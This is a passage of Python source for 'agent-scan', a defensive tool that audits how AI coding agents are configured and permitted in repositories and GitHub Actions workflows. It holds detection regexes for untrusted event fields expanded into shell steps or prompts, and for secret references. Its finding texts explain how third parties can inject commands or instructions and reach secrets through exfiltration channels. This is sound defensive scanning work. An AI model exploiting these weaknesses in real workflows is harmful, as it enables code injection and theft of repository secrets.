CLI_CALL = re.compile(r"(?:^|[\s;&|(`])(?:claude|(?:npx|bunx|pnpx)\s+(?:-\S+\s+)*@anthropic-ai/claude-code(?:@\S+)?)\s+([^\n]*)")
THIRD_PARTY_EVENTS = {"issues", "issue_comment", "pull_request", "pull_request_target", "pull_request_review",
                      "pull_request_review_comment", "discussion", "discussion_comment", "workflow_run", "fork", "watch"}
SECRET_CONTEXT = {"issues", "issue_comment", "pull_request_target", "workflow_run", "discussion", "discussion_comment"}
HEAD_REF = re.compile(r"head\.(sha|ref)|head_(sha|ref|branch)|refs/pull/|head\.repo|head_repository|pull_request\.number|issue\.number")
SECRET_REF = re.compile(r"secrets(?:\.|\[\s*['\"])([A-Za-z_]\w*)")
MODEL_KEYS = re.compile(r"(?i)^(ANTHROPIC|CLAUDE|OPENAI|OPENCODE|OPENROUTER|GEMINI|GOOGLE_GENERATIVE_AI)_|^GITHUB_TOKEN$")
INJECT = re.compile(r"\$\{\{[^}]*github\.(event\.(issue|comment|pull_request|review|discussion|workflow_run)[\w.]*\.(title|body|ref|head_branch|label|message)|head_ref)\b[^}]*\}\}")


def parse_cli(text: str):
    """Extract allow, deny, mode and settings from claude arguments."""
    text = re.sub(r"\\\n", " ", text)
    text = "\n".join(l for l in text.splitlines() if not l.lstrip().startswith("#"))
    try:
        words = shlex.split(text)
    except ValueError:
        words = text.split()
    allow, deny, mode, settings, extra_mcp = [], [], None, None, False
    i = 0
    while i < len(words):
        w, eq, val = words[i].partition("=")
        if not w.startswith("--"):
            i += 1
            continue
        vals = [val] if eq else []
        j = i + 1
        multi = w in ("--allowedTools", "--allowed-tools", "--disallowedTools", "--disallowed-tools")
        while j < len(words) and not words[j].startswith("--") and (multi or not vals):
            if words[j] in ("|", "&&", ";", ">", ">>", "||"):
                break
            vals.append(words[j])
            j += 1
        if w in ("--allowedTools", "--allowed-tools"):
            allow += split_rules(vals)
        elif w in ("--disallowedTools", "--disallowed-tools"):
            deny += split_rules(vals)
        elif w == "--permission-mode" and vals:
            mode = "default" if vals[0] == "manual" else vals[0]
        elif w == "--dangerously-skip-permissions":
            mode = "bypassPermissions"
        elif w == "--settings" and vals:
            settings = vals[0]
        elif w == "--mcp-config":
            extra_mcp = vals[0] if vals else None
        i = max(j, i + 1) if vals and not eq else i + 1
    return allow, deny, mode, settings, extra_mcp


def triggers(doc: dict) -> set:
    on = doc.get("on", doc.get(True))  # YAML 1.1 reads `on` as true
    if isinstance(on, str):
        return {on}
    return {str(e) for e in on} if isinstance(on, (list, dict)) else set()


def scan_workflow(report: Report, path: Path, rel: str):
    text = read_text(path, report.root)
    if text is None:
        report.incomplete.append(f"{rel}: unreadable or too large")
        return
    if not re.search(r"(?i)claude|opencode", text):
        return
    if yaml is None:
        report.incomplete.append(f"{rel}: PyYAML is required to analyze workflows (pip install pyyaml)")
        return
    try:
        doc = yaml.safe_load(text)
    except (yaml.YAMLError, RecursionError, ValueError):
        report.incomplete.append(f"{rel}: not valid YAML")
        return
    doc = as_dict(doc)
    events = triggers(doc)
    for job_id, job in as_dict(doc.get("jobs")).items():
        job = as_dict(job)
        steps = [as_dict(s) for s in as_list(job.get("steps"))]
        for idx, step in enumerate(steps):
            uses = AI_ACTION.match(str(step.get("uses", "")))
            run = str(step.get("run", ""))
            joined = re.sub(r"\\\n", " ", run)
            calls = [m.group(1) for m in CLI_CALL.finditer(joined)
                     if re.search(r"(?:^|\s)(-p|--print|--dangerously-skip-permissions|--permission-mode)(?=\s|=|$)", m.group(1))]
            if uses or calls:
                scan_ai_step(report, rel, text, doc, events, str(job_id), job, steps[:idx], step, uses, calls)
            uses = OC_ACTION.match(str(step.get("uses", "")))
            calls = [m.group(1) for m in OC_CALL.finditer(joined)]
            if uses or calls:
                scan_ai_step(report, rel, text, doc, events, str(job_id), job, steps[:idx], step, uses, calls, "opencode")


def assess_oc_step(report, agent, doc, job, step, calls, rel, text):
    """In CI, opencode applies the configuration committed at the root of the repository."""
    cfg, servers = oc_load(report, report.root, None, None)
    env = {k: str(v) for part in (doc, job, step) for k, v in as_dict(part.get("env")).items()}
    for key in ("OPENCODE_CONFIG_CONTENT", "OPENCODE_PERMISSION"):
        if env.get(key):
            try:
                data = json.loads(strip_jsonc(env[key]))
                cfg.rules += oc_rules({"permission": data} if key == "OPENCODE_PERMISSION" else as_dict(data), rel, text)
            except (ValueError, RecursionError):
                report.incomplete.append(f"{rel}: {key} is not valid JSON or uses expressions")
    if env.get("OPENCODE_CONFIG") or env.get("OPENCODE_CONFIG_DIR"):
        report.incomplete.append(f"{rel}: the configuration set by OPENCODE_CONFIG or OPENCODE_CONFIG_DIR was not applied to this job")
    args = " ".join(calls)
    chosen = re.search(r"--agent[= ]([\w/.-]+)", args)
    name = str(as_dict(step.get("with")).get("agent") or (chosen.group(1) if chosen else cfg.default_agent))
    auto = bool(re.search(r"--(auto|dangerously-skip-permissions)\b", args))
    cfg.file = rel
    if auto:
        report.add("PER-005", "high", "opencode runs in CI without asking for any permission",
                   "`--auto` approves everything that is not explicitly denied, with the job's secrets and token.",
                   "Remove `--auto` and allow only the commands the job needs.", rel, line_of(text, "--auto", "--dangerously-skip-permissions"))
    oc_assess(report, agent, cfg, name, servers, auto=auto)


def scan_ai_step(report, rel, text, doc, events, job_id, job, before, step, uses, calls, tool="Claude"):
    opencode = tool == "opencode"
    agent = Agent(f"{tool} in CI ({Path(rel).name}, job {redact(job_id, 40)})")
    with_ = {k: ("" if v is None else str(v)) for k, v in as_dict(step.get("with")).items()}
    anchor = str(step.get("uses")) if uses else next((l for l in str(step.get("run")).splitlines() if tool.lower() in l), tool).strip()
    line = line_of(text, anchor)
    outsiders = events & THIRD_PARTY_EVENTS
    if outsiders:
        agent.inputs.append("content from " + ", ".join(sorted(outsiders)))

    policy = Policy()
    allow, deny, mode, settings, extra_mcp = parse_cli("" if opencode else with_.get("claude_args", "") if uses else "\n".join(calls))
    if uses and not opencode:  # inputs from older versions of the action
        allow += split_rules(with_.get("allowed_tools"))
        deny += split_rules(with_.get("disallowed_tools"))
        settings = with_.get("settings") or settings
    servers = []
    policy.allow = [Rule(r, rel, line_of(text, r, "allowedTools", "allowed_tools", anchor)) for r in allow]
    policy.deny = [Rule(r, rel, line) for r in deny]
    if settings and settings.lstrip().startswith("{"):
        try:
            data = as_dict(json.loads(settings))
            perms = as_dict(data.get("permissions"))
            for key in ("allow", "ask", "deny"):
                getattr(policy, key).extend(Rule(str(r), rel, line_of(text, r)) for r in as_list(perms.get(key)))
            mode = mode or perms.get("defaultMode")
            policy.sandbox = as_dict(data.get("sandbox"))
            scan_env(report, agent, data.get("env"), rel, text)
            scan_hooks(report, agent, data.get("hooks"), rel, text, report.root)
        except ValueError:
            report.incomplete.append(f"{rel}: the settings field is not valid JSON or uses expressions")
    elif settings:
        report.incomplete.append(f"{rel}: the settings in `{redact(settings, 60)}` were not applied to this job")
    if extra_mcp:
        try:
            servers = scan_mcp(report, as_dict(json.loads(extra_mcp)).get("mcpServers"), rel, text)
        except (ValueError, AttributeError):
            report.incomplete.append(f"{rel}: --mcp-config was not analyzed: {redact(extra_mcp, 60)}")

    outsiders_allowed = with_.get("allowed_non_write_users", "").strip()
    bots = with_.get("allowed_bots", "").strip()
    # The action uses auto mode by default, except when opened to outsiders
    policy.mode = str(mode) if mode else ("auto" if uses and not opencode and not uses.group(1) and not outsiders_allowed and not bots else "default")

    gate = f"{job.get('if', '')} {step.get('if', '')}"
    gated = bool(re.search(r"author_association|github\.actor|sender\.login|user\.login|head\.repo\.full_name", gate))
    anyone = bool(outsiders and (outsiders_allowed == "*" or bots == "*" or
                                 (not uses and not gated and events & SECRET_CONTEXT)))

    if policy.mode == "bypassPermissions":
        report.add("PER-005", "critical" if outsiders else "high", "Claude runs in CI without asking for any permission",
                   "It can run any command with the job's secrets and token." +
                   (" The workflow reads content written by third parties." if outsiders else ""),
                   "Remove that mode and list the tools with --allowedTools.", rel,
                   line_of(text, "dangerously-skip-permissions", "bypassPermissions", anchor))
    if outsiders_allowed:
        report.add("CI-001", "critical" if outsiders_allowed == "*" else "medium",
                   "Anyone can trigger the agent" if outsiders_allowed == "*" else "Users without write access can trigger the agent",
                   "`allowed_non_write_users` disables the action's main check.",
                   "Remove the field, or use it only with minimal permissions and very narrow tools.", rel, line_of(text, "allowed_non_write_users"))
    if bots == "*":
        report.add("CI-002", "high", "Any bot can trigger the agent",
                   "With `allowed_bots: '*'` the app's permissions are not checked. In a public repository, a third party can use their own app.",
                   "List the bots you trust.", rel, line_of(text, "allowed_bots"))
    if not uses and anyone:
        report.add("CI-003", "high", f"{tool} is launched from the command line without checking who triggers it",
                   f"Anyone can cause the events {', '.join(sorted(events & SECRET_CONTEXT))}, and the job has access to secrets.",
                   f"Add an `if:` with author_association, or use {'the opencode action' if opencode else 'claude-code-action'}, which checks for write access.", rel, line)

    # Fork code with the base repository's secrets
    if events & {"pull_request_target", "workflow_run", "issue_comment"}:
        for s in before:
            w = as_dict(s.get("with"))
            ref = f"{w.get('ref', '')} {w.get('repository', '')}"
            run = str(s.get("run", ""))
            if (str(s.get("uses", "")).startswith("actions/checkout@") and HEAD_REF.search(ref) and w.get("path") in (None, "", ".")) \
                    or re.search(r"gh pr checkout|git (fetch|checkout)[^\n]*(refs/pull|head[._](sha|ref))", run):
                report.add("CI-004", "critical" if events & {"pull_request_target", "workflow_run"} else "high",
                           f"The job checks out third-party code and runs {tool} with the repository's secrets",
                           "Whoever opens a pull request controls the files the agent reads and runs.",
                           "Check out the base branch at the root and the third-party one in a subfolder (`path:` and `--add-dir`).",
                           rel, line_of(text, w.get("ref"), "gh pr checkout", anchor))
                break

    # Token permissions
    perms = job.get("permissions", doc.get("permissions"))
    pline = line_of(text, "permissions:", anchor)
    writes = []
    if perms is None:
        report.add("CI-005", "medium", "The workflow does not declare permissions for GITHUB_TOKEN",
                   "It inherits the repository defaults, which may include write access to everything.",
                   "Add `permissions:` with the minimum, for example `contents: read`.", rel, line)
    elif perms == "write-all":
        writes = ["everything"]
        report.add("CI-005", "high", "GITHUB_TOKEN can write to everything", "The agent can change code, releases and packages.",
                   "Declare only the permissions you need.", rel, line_of(text, "write-all"))
    else:
        writes = [k for k, v in as_dict(perms).items() if v == "write" and k != "id-token"]
        if anyone and set(writes) & {"contents", "actions", "packages", "deployments"}:
            report.add("CI-005", "high", "A third party can end up writing to the repository",
                       f"The token can write to {', '.join(writes)} and anyone can trigger the agent.",
                       "Lower `contents` to read.", rel, pline)
    agent.permissions.append(("GITHUB_TOKEN writes to", FREE if writes else (ASKS if perms is None else BLOCKED),
                              ", ".join(writes) or ("not declared" if perms is None else "nothing")))

    # Secrets within reach
    names = set()
    for env in (doc.get("env"), job.get("env"), step.get("env")):
        for v in as_dict(env).values():
            names |= set(SECRET_REF.findall(str(v)))
    if re.search(r"toJSON\(\s*secrets\s*\)", json.dumps([doc.get("env"), job.get("env"), step], default=str)):
        names.add("all secrets")
    token = SECRET_REF.findall(with_.get("github_token", "") + str(as_dict(step.get("env")).get("GITHUB_TOKEN", "")))
    pat = [t for t in token if t != "GITHUB_TOKEN"]
    names |= set(pat)
    extra = sorted(n for n in names if not MODEL_KEYS.match(n))
    agent.data += [f"secret {n}" for n in extra]
    agent.data.append("model key and GITHUB_TOKEN")
    if pat:
        report.add("CI-006", "high" if anyone or outsiders_allowed else "medium", "The agent uses a personal or long-lived token",
                   f"`{pat[0]}` does not expire when the job ends and may give access to more repositories.",
                   "Use `secrets.GITHUB_TOKEN` or a short-lived GitHub App token.", rel, line_of(text, pat[0]))

    if uses and not re.fullmatch(r"[0-9a-f]{40}", uses.group(3)):
        report.add("CI-007", "low", f"The {tool} action is not pinned to a commit",
                   f"`@{redact(uses.group(3), 40)}` can change its content and run with your secrets.",
                   "Pin the full SHA and update it with Dependabot.", rel, line)
    if with_.get("show_full_output", "").lower() == "true":
        report.add("CI-008", "high" if extra else "medium", "The agent's full output is written to the logs",
                   "In a public repository, anyone can read whatever the agent has read or printed.",
                   "Remove `show_full_output`.", rel, line_of(text, "show_full_output"))
    for field_, body in (("prompt", with_.get("prompt", "")), ("run", str(step.get("run", "")))):
        m = INJECT.search(body)
        if m:
            in_run = field_ == "run"
            report.add("CI-009", "critical" if in_run else "medium",
                       "A third party can run commands in the job" if in_run else "The prompt includes text written by third parties",
                       f"`{redact(m.group(0))}` is expanded before " + ("the shell starts, so a title can contain commands." if in_run else "it reaches the model, which reads it as part of your instructions."),
                       "Pass the value through `env:` and quote the variable." if in_run else "Ask the agent to read the issue with a tool and treat it as data.",
                       rel, line_of(text, m.group(0)))

    if opencode:
        assess_oc_step(report, agent, doc, job, step, calls, rel, text)
    else:
        assess_policy(report, agent, policy, servers, ci=True)
    publish = [w for w in writes if w in ("issues", "pull-requests", "discussions", "contents", "everything")]
    if publish:
        agent.channels.append(Channel("GitHub comments or branches", "visible to everyone if the repository is public",
                                      REVIEWED if policy.mode == "auto" else FREE if anyone else ASKS, False))
    # Without extra secrets there is less to steal: report only if there is an open way out or anyone can trigger it
    if extra or anyone or any(c.arbitrary and c.state == FREE for c in agent.channels):
        exfiltration(report, agent, rel, line, attacker_starts=anyone)
    report.agents.append(agent)


# ---------------------------------------------------------------- scan

OTHER_AGENTS = {"Codex": [".codex"], "Gemini CLI": [".gemini", "GEMINI.md"], "Cursor": [".cursor", ".cursorrules"],
                "GitHub Copilot": [".github/copilot-instructions.md", ".github/agents"],
                "Windsurf": [".windsurf", ".windsurfrules"], "Cline": [".clinerules"], "Aider": [".aider.conf.yml"]}
INSTRUCTION_FILES = {"CLAUDE.md", "CLAUDE.local.md", "AGENTS.md", "GEMINI.md", ".cursorrules", ".windsurfrules",
                     "copilot-instructions.md"}


def scan(root: Path, include_user: bool = False, exclude=(), home: Path | None = None) -> Report:
    report = Report(root)
    folders, sensitive, instructions, workflows, other_mcp = {root}, [], [], [], []
    oc_folders = set()

    def excluded(rel):
        return any(fnmatch.fnmatch(rel, p) or fnmatch.fnmatch(rel, p.rstrip("/") + "/*") for p in exclude)

    def failed(err):
        report.incomplete.append(f"{os.path.relpath(err.filename or '?', root)}: cannot open the folder")

    for cur, dirs, files in os.walk(root, onerror=failed):
        base = Path(cur)
        keep = []
        for d in sorted(dirs):
            rel = (base / d).relative_to(root).as_posix()
            if d in SKIP_DIRS or excluded(rel):
                continue
            if os.path.islink(base / d):
                if d in (".claude", ".opencode"):
                    report.incomplete.append(f"{rel}: is a symlink and was not followed")
                continue
            if d == ".opencode":
                oc_folders.add(base)
            keep.append(d)
        dirs[:] = keep
        in_agent = {".claude", ".opencode", ".agents"} & set(base.relative_to(root).parts)
        for f in sorted(files):
            rel = (base / f).relative_to(root).as_posix()
            if excluded(rel):
                continue
            if base.name == ".claude" and f in ("settings.json", "settings.local.json"):
                folders.add(base.parent)
            elif f in ("opencode.json", "opencode.jsonc") and base.name != ".opencode":
                oc_folders.add(base)
            elif f == ".mcp.json":
                folders.add(base)
            elif f == "mcp.json" and base.name in (".cursor", ".vscode"):
                other_mcp.append((base / f, rel))
            elif rel.startswith(".github/workflows/") and f.endswith((".yml", ".yaml")):
                workflows.append((base / f, rel))
            elif f in INSTRUCTION_FILES or (in_agent and f.endswith(".md")) or f.endswith(".mdc"):
                instructions.append((base / f, rel))
            if is_sensitive(f):
                sensitive.append(rel)

    user = (home or Path.home()) if include_user else None
    for folder in sorted(folders):
        scan_folder(report, folder, sensitive, user)
    if user and (user / ".config/opencode").is_dir():
        oc_folders.add(root)
    for folder in sorted(oc_folders):
        scan_opencode(report, folder, sensitive, user)
    for path, rel in other_mcp:
        data, text = load_json(report, path, root, rel, jsonc=True)
        if data:
            scan_mcp(report, data.get("mcpServers") or data.get("servers"), rel, text)
    for path, rel in instructions:
        scan_instructions(report, path, rel)
    for path, rel in workflows:
        scan_workflow(report, path, rel)
    report.unsupported = [a for a, paths in OTHER_AGENTS.items() if any((root / p).exists() for p in paths)]
    report.incomplete = list(dict.fromkeys(report.incomplete))
    report.findings.sort(key=lambda f: (-SEVERITIES.index(f.severity), f.file, f.line, f.rule))
    return report


# ---------------------------------------------------------------- output

def worst(report: Report) -> str:
    return max((f.severity for f in report.findings), key=SEVERITIES.index, default="info")


def verdict(report: Report) -> str:
    if report.findings:
        return SEV_LABEL[worst(report)]
    return "UNDETERMINED" if report.incomplete else "NO FINDINGS"


def as_json(report: Report) -> dict:
    return {"version": VERSION, "risk": worst(report) if report.findings else ("unknown" if report.incomplete else "none"),
            "agents": [{"name": a.name, "mode": a.mode,
                        "permissions": [{"capability": c, "state": s, "evidence": e} for c, s, e in a.permissions],
                        "sensitive_data": a.data, "untrusted_inputs": a.inputs,
                        "exfiltration_channels": [vars(c) for c in a.channels]} for a in report.agents],
            "findings": [{**vars(f), "nist_800_53": f.controls} for f in report.findings], "incomplete": report.incomplete,
            "detected_not_analyzed": report.unsupported}


def to_text(report: Report, color: bool) -> str:
    codes = {"critical": "1;31", "high": "31", "medium": "33", "low": "36", "info": "2",
             FREE: "31", REVIEWED: "33", ASKS: "36", BLOCKED: "32"}

    def paint(s, k):
        return f"\033[{codes[k]}m{s}\033[0m" if color else s

    out = [f"agent-scan {VERSION} · overall risk: {verdict(report)}", ""]
    for a in report.agents:
        out.append(f"■ {a.name} (mode: {redact(a.mode, 30)})")
        for cap, state, ev in a.permissions:
            out.append(f"  {paint(f'{state:<10}', state)} {cap}" + (f": {ev}" if ev else ""))
        for c in a.channels:
            if c.state != BLOCKED:
                out.append(f"  {paint(f'{c.state:<10}', c.state)} Data can leave through {c.name} → {c.dest}")
        out.append("")
    for f in report.findings:
        out += [f"{paint('[' + SEV_LABEL[f.severity] + ']', f.severity)} {f.rule} {f.title}",
                f"    {f.file}:{f.line}", f"    {f.detail}", f"    Fix: {f.fix}",
                f"    Related controls ({NIST_CATALOG}): {', '.join(f.controls)}", ""]
    if report.incomplete:
        out += ["Incomplete analysis:"] + [f"  - {redact(i, 300)}" for i in report.incomplete] + [""]
    if report.unsupported:
        out += ["Agents detected whose permissions are not analyzed: " + ", ".join(report.unsupported), ""]
    count = {s: sum(f.severity == s for f in report.findings) for s in SEVERITIES}
    out.append("Total: " + ", ".join(f"{count[s]} {SEV_LABEL[s].lower()}" for s in reversed(SEVERITIES) if s != "info"))
    return "\n".join(out)


def md(s) -> str:
    """Text from the analyzed repository: it must not inject Markdown or HTML."""
    s = str(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
    s = re.sub(r"([\\|*_\[\]!#])", r"\\\1", s)
    s = re.sub(r"(?i)\b(https?):(?=//)", r"\1&#58;", s).replace("@", "&#64;")
    return s.replace("`", "'").replace("\n", " ")


def to_markdown(report: Report) -> str:
    out = ["## agent-scan", "", f"**Overall risk: {verdict(report)}**", ""]
    if report.findings:
        out += [f"| Risk | Finding | Where | Fix | {NIST_CATALOG} |", "|---|---|---|---|---|"]
        out += [f"| {SEV_LABEL[f.severity]} | **{md(f.title)}**<br>{md(f.detail)} | {md(f.file)}:{f.line} | {md(f.fix)} | {', '.join(f.controls)} |"
                for f in report.findings]
        out.append("")
    for a in report.agents:
        out += [f"### {md(a.name)}", "", f"Mode: {md(redact(a.mode, 30))}", "", "| Permission | State | Detail |", "|---|---|---|"]
        out += [f"| {md(c)} | {s} | {md(e)} |" for c, s, e in a.permissions]
        out += [f"| Way out through {md(c.name)} | {c.state} | {md(c.dest)} |" for c in a.channels]
        out.append("")
    if report.incomplete:
        out += ["**Incomplete analysis**", ""] + [f"- {md(redact(i, 300))}" for i in report.incomplete] + [""]
    if report.unsupported:
        out.append("Agents detected whose permissions are not analyzed: " + ", ".join(report.unsupported))
    return "\n".join(out)


def to_sarif(report: Report) -> dict:
    level = {"critical": "error", "high": "error", "medium": "warning", "low": "note", "info": "note"}
    score = {"critical": "9.5", "high": "8.0", "medium": "5.5", "low": "3.0", "info": "0.0"}
    rules, results = {}, []
    for f in report.findings:
        rid = f"{f.rule}/{f.severity}"
        rules.setdefault(rid, {"id": rid, "shortDescription": {"text": f.title}, "help": {"text": f.fix},
                               "properties": {"security-severity": score[f.severity], "tags": ["security", "ai-agent"] + [f"NIST-800-53/{c}" for c in f.controls]}})
        results.append({"ruleId": rid, "level": level[f.severity], "message": {"text": f"{f.title}. {f.detail} Fix: {f.fix}"},
                        "locations": [{"physicalLocation": {"artifactLocation": {"uri": f.file.replace("~/", "home/") or "."},
                                                            "region": {"startLine": max(1, f.line)}}}]})
    return {"$schema": "https://json.schemastore.org/sarif-2.1.0.json", "version": "2.1.0",
            "runs": [{"tool": {"driver": {"name": "agent-scan", "version": VERSION, "rules": list(rules.values())}},
                      "invocations": [{"executionSuccessful": not report.incomplete}], "results": results}]}


def render(report: Report, fmt: str, color: bool = False) -> str:
    if fmt == "json":
        return json.dumps(as_json(report), ensure_ascii=False, indent=2)
    if fmt == "sarif":
        return json.dumps(to_sarif(report), ensure_ascii=False, indent=2)
    return to_markdown(report) if fmt == "markdown" else to_text(report, color)


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(prog="agent-scan", description="Detects an AI agent's permissions and the ways it could exfiltrate data.")
    ap.add_argument("path", nargs="?", default=".", help="folder to analyze (default: the current one)")
    ap.add_argument("--include-user", action="store_true", help="include your personal configuration in ~/.claude")
    ap.add_argument("--format", choices=["text", "json", "markdown", "sarif"], default="text")
    ap.add_argument("--output", action="append", default=[], metavar="FORMAT=FILE", help="also write a report; can be repeated")
    ap.add_argument("--fail-on", choices=["never"] + SEVERITIES[1:], default="never",
                    help="exit with an error if there is a finding at this level or above, or if the analysis is incomplete")
    ap.add_argument("--ignore", action="append", default=[], metavar="RULE[:FILE]", help="skip a rule; can be repeated")
    ap.add_argument("--exclude", action="append", default=[], metavar="PATTERN", help="skip paths; can be repeated")
    ap.add_argument("--version", action="version", version=VERSION)
    args = ap.parse_args(argv)
    for stream in (sys.stdout, sys.stderr):
        if hasattr(stream, "reconfigure"):
            stream.reconfigure(encoding="utf-8", errors="replace")
    root = Path(args.path)
    if not root.is_dir():
        ap.error(f"folder does not exist: {root}")
    outputs = []
    for o in args.output:
        fmt, sep, dest = o.partition("=")
        if not sep or fmt not in ("text", "json", "markdown", "sarif") or not dest:
            ap.error("--output expects FORMAT=FILE, for example sarif=report.sarif")
        outputs.append((fmt, dest))

    report = scan(root.resolve(), args.include_user, args.exclude)
    ignores = [i.partition(":") for i in args.ignore]
    kept = [f for f in report.findings if not any(r == f.rule and (not p or fnmatch.fnmatch(f.file, p)) for r, _, p in ignores)]
    hidden = len(report.findings) - len(kept)
    report.findings = kept
    for fmt, dest in outputs:
        Path(dest).write_text(render(report, fmt) + "\n", encoding="utf-8")
    print(render(report, args.format, sys.stdout.isatty() and "NO_COLOR" not in os.environ))
    if hidden:
        print(f"{hidden} finding(s) skipped with --ignore", file=sys.stderr)
    if args.fail_on == "never":
        return 0
    if any(SEVERITIES.index(f.severity) >= SEVERITIES.index(args.fail_on) for f in report.findings):
        return 1
    return 3 if report.incomplete else 0


if __name__ == "__main__":
    sys.exit(main())
